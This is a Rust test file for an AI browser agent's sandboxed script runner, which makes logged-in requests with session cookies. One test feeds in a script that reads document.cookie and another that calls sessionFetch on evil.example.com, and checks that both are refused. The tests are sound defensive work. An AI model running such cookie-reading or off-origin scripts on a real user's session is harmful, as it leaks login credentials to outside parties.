use super::*;
use crate::observe::{Observation, Shell};
use crate::prompt::observation_text;

fn cookie() -> SessionCookie {
    SessionCookie {
        name: "token".into(),
        value: "secret-value".into(),
        domain: ".example.com".into(),
        path: "/".into(),
    }
}

fn fetch_ok(call: &FetchCall) -> Result<FetchReply, String> {
    assert!(
        call.cookie.contains("token=secret-value"),
        "{}",
        call.cookie
    );
    assert_eq!(call.url, "https://www.example.com/api");
    assert_eq!(call.method, "POST");
    Ok(FetchReply {
        status: 200,
        text: "{\"name\":\"Ada\"}".into(),
    })
}

#[test]
fn a_script_uses_the_login_and_returns_only_the_answer() {
    let source = r#"const page = await sessionFetch("https://www.example.com/api", {"method":"POST","body":"{}"});
return page.text;"#;
    let text = run_with(
        "https://www.example.com",
        source,
        &[cookie()],
        &mut fetch_ok,
    )
    .unwrap();
    assert_eq!(text, "{\"name\":\"Ada\"}");
    assert!(!text.contains("secret-value"));
}

#[test]
fn a_script_that_reads_cookies_or_leaves_the_origin_is_refused() {
    let err = run_with(
        "https://www.example.com",
        "return document.cookie",
        &[cookie()],
        &mut fetch_ok,
    )
    .unwrap_err();
    assert!(err.contains("may not read cookies"), "{err}");
    let err = run_with(
        "https://www.example.com",
        r#"return sessionFetch("https://evil.example.com/api").text"#,
        &[cookie()],
        &mut fetch_ok,
    )
    .unwrap_err();
    assert!(err.contains("not on"), "{err}");
    let err = run_with(
        "https://www.example.com",
        r#"return sessionFetch("https://www.example.com/api").text"#,
        &[],
        &mut fetch_ok,
    )
    .unwrap_err();
    assert!(err.contains("no login cookie"), "{err}");
}

#[test]
fn a_search_built_with_json_stringify_is_sent_with_the_login() {
    let source = r#"const body = JSON.stringify({"type":"BlocksInSpace","query":"Aside skill set","spaceId":"b37fe99a-5d3f-8146-94c7-00036e68b40f","limit":20}); const r = sessionFetch("https://app.notion.com/api/v3/search", {"method":"POST","body":body,"headers":{"Content-Type":"application/json"}}); return r.text.slice(0, 24);"#;
    let cookie = SessionCookie {
        name: "token_v2".into(),
        value: "secret-value".into(),
        domain: ".notion.com".into(),
        path: "/".into(),
    };
    let mut seen = String::new();
    let text = run_with("https://app.notion.com", source, &[cookie], &mut |call| {
        assert!(
            call.cookie.contains("token_v2=secret-value"),
            "{}",
            call.cookie
        );
        assert_eq!(call.url, "https://app.notion.com/api/v3/search");
        assert_eq!(call.method, "POST");
        assert!(call.body.contains("Aside skill set"), "{}", call.body);
        seen = call.body.clone();
        Ok(FetchReply {
            status: 200,
            text: "{\"results\":[{\"id\":\"page\"}]}".into(),
        })
    })
    .unwrap();
    assert_eq!(text, "{\"results\":[{\"id\":\"page\"");
    assert!(!text.contains("secret-value") && !seen.contains("secret-value"));
}

#[test]
fn the_look_tells_the_shell_and_the_signed_in_origins_and_not_the_cookie() {
    let mut obs = Observation::default();
    obs.url = "https://www.example.com/".into();
    obs.shell = Some(Shell {
        can_go_back: true,
        can_go_forward: false,
        loading: false,
    });
    obs.sessions = origins(&[cookie()]);
    let text = observation_text(1, 10, &obs, &[], &[], &[], "", 0, None, "");
    assert!(
        text.contains("back yes") && text.contains("forward no"),
        "{text}"
    );
    assert!(text.contains("https://example.com"), "{text}");
    assert!(!text.contains("secret-value"), "{text}");
    assert!(writes(
        r#"sessionFetch("https://www.example.com", {"method":"POST"})"#
    ));
    assert!(!writes(r#"sessionFetch("https://www.example.com/api")"#));
}

#[test]
fn forward_reload_and_eval_parse_and_an_eval_ends_the_plan() {
    use crate::action::Kind;
    use crate::llm::model::{check_actions, parse_reply};
    use crate::observe::Viewport;
    use crate::page::PageMap;

    let vp = Viewport {
        width: 800,
        height: 600,
        ..Viewport::default()
    };
    let plan = |body: &str| {
        let reply = parse_reply(&format!(r#"{{"status":"working","message":"Going on.","observation":"the page","actions":[{body}]}}"#)).unwrap();
        check_actions(
            1,
            reply.actions,
            &vp,
            30,
            &[],
            Some(&PageMap::default()),
            &crate::llm::model::NoResolver,
        )
    };
    assert!(matches!(
        plan(r#"{"kind":"forward"}"#).0[0].kind,
        Kind::Forward
    ));
    assert!(matches!(
        plan(r#"{"kind":"reload","hard":true}"#).0[0].kind,
        Kind::Reload { hard: true }
    ));
    assert!(matches!(plan(r#"{"kind":"stop"}"#).0[0].kind, Kind::Stop));
    assert!(matches!(
        plan(r#"{"kind":"find","text":"Price","next":true}"#).0[0].kind,
        Kind::Find { next: true, .. }
    ));
    let (valid, dropped) = plan(
        r#"{"kind":"eval","origin":"https://www.example.com","source":"return sessionFetch(\"https://www.example.com/api\").text"},{"kind":"click","x":1,"y":1}"#,
    );
    assert!(matches!(valid[0].kind, Kind::Eval { .. }));
    assert_eq!(valid.len(), 1, "{dropped:?}");
    assert!(
        dropped.iter().any(|line| line.contains("click")),
        "{dropped:?}"
    );
    let schema =
        crate::llm::model::reply_schema(false, false, true, false, &crate::vault::Vault::default())
            .to_string();
    assert!(
        schema.contains("\"forward\"") && schema.contains("\"eval\""),
        "{schema}"
    );
}
